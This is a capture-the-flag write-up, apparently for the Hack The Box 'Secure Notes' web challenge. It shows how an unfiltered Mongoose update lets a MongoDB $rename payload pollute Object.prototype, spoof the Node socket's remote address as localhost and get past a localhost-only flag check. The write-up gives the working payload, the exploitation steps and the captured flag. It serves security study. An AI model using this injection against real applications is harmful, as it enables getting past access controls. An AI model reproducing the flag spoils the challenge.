# Secure Notes :  Technical Writeup

## Challenge overview
Secure Notes is a Node.js/Express note-taking application backed by MongoDB (Mongoose). The flag endpoint `GET /flag` is intentionally restricted to localhost (`req.connection.remoteAddress === 127.0.0.1` / `:1` / `:ffff:127.0.0.1`). The objective is to bypass that restriction from an external client.

## Attack surface analysis
Endpoints:
- `GET /flag` :  flag, localhost-only.
- `POST /create` :  creates a note (`title`, `content`; both validated as strings).
- `GET /get/:noteId` :  returns a note by `_id`.
- `POST /update` :  `Note.findByIdAndUpdate(noteId, req.body)`; the whole body is the update document.

No server-side fetch/SSRF, no XSS (all output uses `escapeHtml`/`.textContent`/`.value`), no other routes, MongoDB not exposed externally. The only interesting sink is `/update`.

## Vulnerability: Prototype pollution via MongoDB `$rename`
`POST /update` does:
```js
const { noteId } = req.body;
await Note.findByIdAndUpdate(noteId, req.body);
```
`req.body` flows unfiltered into Mongoose as the update document, so MongoDB update operators are injectable. Using `$rename`:
```json
{
  "noteId": "<noteId>",
  "$rename": {
    "title": "__proto__._peername.address",
    "content": "__proto__._peername.family"
  }
}
```
renames `title`/`content` into `__proto__._peername.address` / `__proto__._peername.family` with values `127.0.0.1` / `IPv4`.

When Mongoose materialises the document, `doc.__proto__` is `Object.prototype`; the assignment pollutes the global prototype:
```
Object.prototype._peername = { address: "127.0.0.1", family: "IPv4" }
```

## Address spoofing → flag
Node's `Socket.remoteAddress` getter is lazy:
```js
get remoteAddress() {
  if (!this._peername) this._peername = this._handle.getpeername();
  return this._peername ? this._peername.address : undefined;
}
```
Because `this._peername` is now truthy (inherited from the polluted `Object.prototype`), the real `getpeername()` call is skipped and `remoteAddress` returns `127.0.0.1`. `GET /flag` then sees a localhost address and returns the flag as plain text.

## Exploitation
1. `POST /create` with `{"title":"127.0.0.1","content":"IPv4"}` → obtain `<noteId>`.
2. `POST /update` with the `$rename` payload above → pollutes `Object.prototype`.
3. `GET /flag` → `HTB{m0ng00s3_pr0t0typ3_p0llus10n_c0mb1n3d_w1th_1nt3rn4l_n0d3_g4dg3ts!}`.

The pollution is process-wide, so it persists for all subsequent requests to the same Node process.

## Proof of evidence
Raw `/flag` response:
```
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
Content-Length: 70

HTB{m0ng00s3_pr0t0typ3_p0llus10n_c0mb1n3d_w1th_1nt3rn4l_n0d3_g4dg3ts!}
```

## References
- Challenge source: `a12c7366-59b8-49ff-bb42-e835e55f1220.zip` (extracted to `web_secure_notes/`, `challenge/src/app.js`).
- Related technique: Mongoose update operator injection → `__proto__` prototype pollution → Node socket address spoofing.
